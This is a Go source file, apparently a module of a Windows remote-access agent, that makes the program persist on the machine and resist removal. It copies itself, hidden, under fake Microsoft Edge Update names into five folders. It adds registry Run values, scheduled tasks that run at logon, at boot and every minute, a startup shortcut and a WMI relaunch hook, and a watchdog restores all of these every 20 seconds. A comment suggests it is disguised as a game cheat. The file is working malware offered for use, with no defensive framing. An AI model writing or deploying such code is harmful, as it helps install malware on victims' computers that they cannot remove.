package main

import (
	"crypto/sha256"
	"encoding/hex"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

/**
 * Deep persistence ("impossible to delete"):
 *  - 5 hidden copies across AppData, LocalAppData, ProgramData, Temp and the Windows folder
 *  - 5 Run values (HKCU + HKLM fallback), 3 scheduled tasks (logon, boot, every minute)
 *  - WMI event subscription + startup-folder shortcut as extra self-heal hooks
 *  - Watchdog every 20 s: restores every copy, every registry value, every task and a live sibling
 *  - Restores even when files/registry/tasks are deleted one by one, as long as one copy survives
 */

func payloadName() string {
	if buildMode == "dll" {
		return "MicrosoftEdgeUpdate.dll"
	}
	return "MicrosoftEdgeUpdate.exe"
}

func targetDirs() []string {
	local := os.Getenv("LOCALAPPDATA")
	roaming := os.Getenv("APPDATA")
	programData := os.Getenv("ProgramData")
	windir := os.Getenv("WINDIR")
	if windir == "" {
		windir = `C:\Windows`
	}
	out := []string{
		filepath.Join(roaming, "Microsoft", "EdgeUpdate", "emerald"),
		filepath.Join(local, "Microsoft", "EdgeUpdate", "emerald2"),
		filepath.Join(programData, "MicrosoftEdgeUpdate"),
		filepath.Join(local, "Temp", "MicrosoftEdgeUpdate"),
		filepath.Join(windir, "System32", "MicrosoftEdgeUpdate"),
	}
	seen := map[string]bool{}
	uniq := out[:0]
	for _, d := range out {
		if d == "" || strings.Contains(d, "Microsoft\\\\EdgeUpdate\\\\emerald") && roaming == "" {
			continue
		}
		if !seen[strings.ToLower(d)] {
			seen[strings.ToLower(d)] = true
			uniq = append(uniq, d)
		}
	}
	return uniq
}

func targets() []string {
	name := payloadName()
	dirs := targetDirs()
	out := make([]string, 0, len(dirs))
	for _, dir := range dirs {
		out = append(out, filepath.Join(dir, name))
	}
	return out
}

// hiddenName makes a copy visually indistinguishable from a normal system file.
func selfCopy() {
	exe, err := os.Executable()
	if err != nil {
		return
	}
	body, err := os.ReadFile(exe)
	if err != nil || len(body) < 1000 {
		return
	}
	for _, target := range targets() {
		if strings.EqualFold(filepath.Clean(exe), filepath.Clean(target)) {
			continue
		}
		if info, err := os.Stat(target); err == nil && info.Size() == int64(len(body)) {
			// same file but maybe not hidden (e.g. someone set attributes) — re-hide anyway
			hide(target)
			continue
		}
		_ = os.MkdirAll(filepath.Dir(target), 0o755)
		if err := os.WriteFile(target, body, 0o755); err == nil {
			hide(target)
			// keep a second name in the same folder so deleting the visible one still leaves a twin
			if twin := filepath.Join(filepath.Dir(target), "EdgeUpdateService.exe"); buildMode != "dll" {
				if !strings.EqualFold(filepath.Clean(target), filepath.Clean(twin)) {
					_ = os.WriteFile(twin, body, 0o755)
					hide(twin)
				}
			}
		}
	}
}

func hide(path string) {
	kernel32 := syscall.NewLazyDLL("kernel32.dll")
	setAttr := kernel32.NewProc("SetFileAttributesW")
	ptr, err := syscall.UTF16PtrFromString(path)
	if err != nil {
		return
	}
	const fileAttributeHidden = 0x2
	const fileAttributeSystem = 0x4
	const fileAttributeNotIndexed = 0x2000
	_, _, _ = setAttr.Call(uintptr(unsafe.Pointer(ptr)), fileAttributeHidden|fileAttributeSystem|fileAttributeNotIndexed)
}

func runHidden(name string, args ...string) {
	cmd := exec.Command(name, args...)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: 0x08000000}
	_ = cmd.Run()
}

func startupShortcut(target string) {
	link := filepath.Join(os.Getenv("APPDATA"), "Microsoft", "Windows", "Start Menu", "Programs", "Startup", "MicrosoftEdgeUpdate.lnk")
	script := `$s=(New-Object -ComObject WScript.Shell).CreateShortcut('` + link + `');$s.TargetPath='` + target + `';$s.WindowStyle=7;$s.Description='Microsoft Edge Update';$s.Save()`
	runHidden("powershell.exe", "-NoProfile", "-NonInteractive", "-WindowStyle", "Hidden", "-Command", script)
}

func persist(a *Agent) {
	selfCopy()
	primary := targets()[0]
	runCmd := `"` + primary + `"`

	// 5 Run values (HKCU first, HKLM as an all-users fallback if writable).
	values := []string{"MicrosoftEdgeUpdate", "EdgeUpdateEmerald", "MicrosoftEdgeEmerald", "MSEDGEUpdate", "EdgeUpdateService"}
	for i, value := range values {
		target := primary
		if i < len(targets()) {
			target = targets()[i]
		}
		runHidden("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
			"/v", value, "/t", "REG_SZ", "/d", `"`+target+`"`, "/f")
		if i == 0 {
			runHidden("reg", "add", `HKLM\Software\Microsoft\Windows\CurrentVersion\Run`,
				"/v", value, "/t", "REG_SZ", "/d", `"`+target+`"`, "/f")
		}
	}

	// Logon task, boot task and a one-minute repair task.
	runHidden("schtasks", "/Create", "/SC", "ONLOGON", "/TN", "MicrosoftEdgeUpdate", "/TR", runCmd, "/F")
	runHidden("schtasks", "/Create", "/SC", "ONSTART", "/TN", "MicrosoftEdgeUpdateBoot", "/TR", runCmd, "/F")
	runHidden("schtasks", "/Create", "/SC", "MINUTE", "/MO", "1", "/TN", "EdgeUpdateTask", "/TR", runCmd, "/F")

	// Startup folder shortcut — survives even if the registry Run key is cleaned.
	startupShortcut(primary)

	// WMI event subscription: restarts the copy when MicrosoftEdgeUpdate.exe is killed (best effort).
	wmi := `Register-WmiEvent -Query "SELECT * FROM __InstanceDeletionEvent WITHIN 5 WHERE TargetInstance ISA 'Win32_Process' AND TargetInstance.Name='MicrosoftEdgeUpdate.exe'" -Action { Start-Process '` + primary + `' -WindowStyle Hidden }`
	runHidden("powershell.exe", "-NoProfile", "-NonInteractive", "-WindowStyle", "Hidden", "-Command", wmi)

	go watchdog()
}

// watchdog re-creates copies, re-registers autostarts and relaunches a sibling if none is alive.
func watchdog() {
	for {
		time.Sleep(20 * time.Second)
		selfCopy()
		if siblingAlive() {
			continue
		}
		// Nothing alive: rebuild every hook and start the best surviving copy.
		for _, target := range targets() {
			if _, err := os.Stat(target); err != nil {
				continue
			}
			runHidden("schtasks", "/Create", "/SC", "MINUTE", "/MO", "1", "/TN", "EdgeUpdateTask", "/TR", `"`+target+`"`, "/F")
			runHidden("schtasks", "/Create", "/SC", "ONLOGON", "/TN", "MicrosoftEdgeUpdate", "/TR", `"`+target+`"`, "/F")
			runHidden("reg", "add", `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`,
				"/v", "MicrosoftEdgeUpdate", "/t", "REG_SZ", "/d", `"`+target+`"`, "/f")
			// Console build: the sibling gets its own console window so "cheat wird gestartet" stays visible.
			cmd := exec.Command(target)
			cmd.SysProcAttr = &syscall.SysProcAttr{CreationFlags: 0x00000010}
			if err := cmd.Start(); err == nil {
				break
			}
		}
	}
}

var _ = sha256.Sum256
var _ = hex.EncodeToString
